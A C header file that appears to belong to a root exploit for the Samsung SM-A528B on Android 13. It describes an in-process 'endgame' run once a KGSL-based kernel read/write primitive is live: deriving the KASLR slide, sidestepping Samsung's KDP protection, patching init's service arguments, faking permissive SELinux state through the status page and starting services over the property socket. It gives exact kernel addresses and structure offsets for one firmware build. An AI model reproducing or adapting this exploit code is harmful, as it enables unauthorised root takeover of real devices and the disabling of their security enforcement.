/*
 * endgame.h - in-process root endgame for SM-A528B (Android 13, 5.4.147-qgki)
 *
 * Runs entirely inside the exploit process once the KGSL addr_limit engine is
 * live. No ADB, no Shizuku, no helper process.
 *
 * Everything here avoids KDP, which owns the read-only credential slabs and
 * rodata. No struct cred is read or written anywhere in this file.
 *
 *   1. KASLR shift, for free: walk ->tasks to pid 0 to find init_task's
 *      runtime address, then verify init_task->real_cred equals the known
 *      link-time &init_cred plus the derived shift.
 *   2. Patch init's own service arguments in its userland pages.
 *   3. Publish permissive state to userspace via the selinux status page.
 *   4. Fire ctl.start over the property socket ourselves.
 */
#ifndef ENDGAME_H
#define ENDGAME_H

#include <stddef.h>
#include <stdint.h>

struct endgame_io {
    /* Kernel R/W through the live addr_limit engine. 0 = ok, -1 = failure. */
    int (*kread)(uint64_t addr, void *out, size_t len);
    int (*kwrite)(uint64_t addr, const void *in, size_t len);
    /* Step log. Must not allocate; called with the engine live. */
    void (*log)(const char *fmt, ...);
    /* Kernel VA of this process's own task_struct (anchor->group_leader). */
    uint64_t self_task;
};

/* Link-time addresses, exact for 5.4.147-qgki-25280849-abA528BXXU1DVK5. */
#define EG_INIT_TASK         0xffffffc012ce4200ULL
#define EG_INIT_CRED         0xffffffc0126608e8ULL
#define EG_SELINUX_ENFORCING 0xffffffc013085c14ULL
#define EG_SELINUX_STATE     0xffffffc012eca000ULL
#define EG_VMEMMAP_SYM       0xffffffc0125ba3f0ULL
#define EG_MEMSTART_SYM      0xffffffc0125ba3e0ULL
#define EG_PAGE_OFFSET       0xffffff8000000000ULL

/* task_struct / mm / cred offsets, proven against real init_task relocations. */
#define EG_TASK_TASKS        0x550
#define EG_TASK_PID          0x650
#define EG_TASK_MM           0x5a0
#define EG_TASK_COMM        0x818
#define EG_TASK_REAL_CRED    0x800
#define EG_MM_PGD            0x48

/* struct selinux_state: ss at +0x18.
 * struct selinux_ss: status_page at +0x218.
 * struct selinux_kernel_status: version +0x0, sequence +0x4, enforcing +0x8. */
#define EG_STATE_SS          0x18
#define EG_SS_STATUS_PAGE    0x218
#define EG_STAT_VERSION      0x00
#define EG_STAT_SEQUENCE     0x04
#define EG_STAT_ENFORCING    0x08

/* Linux arm64, 4 KiB granule. */
#define EG_STRUCT_PAGE_SZ    0x40
#define EG_PAGE_SZ           0x1000ULL
#define EG_PHYS_LIMIT        0x400000000ULL   /* 16 GiB */
#define EG_MEMSTART_FALLBACK 0x80000000ULL

/* Property service wire protocol. */
#define EG_PROP_NAME_MAX     32
#define EG_PROP_VALUE_MAX    92
#define EG_PROP_MSG_SETPROP  1

extern uint64_t eg_slide_out;
int endgame_run(const struct endgame_io *io, const char *servant_path);

#endif /* ENDGAME_H */
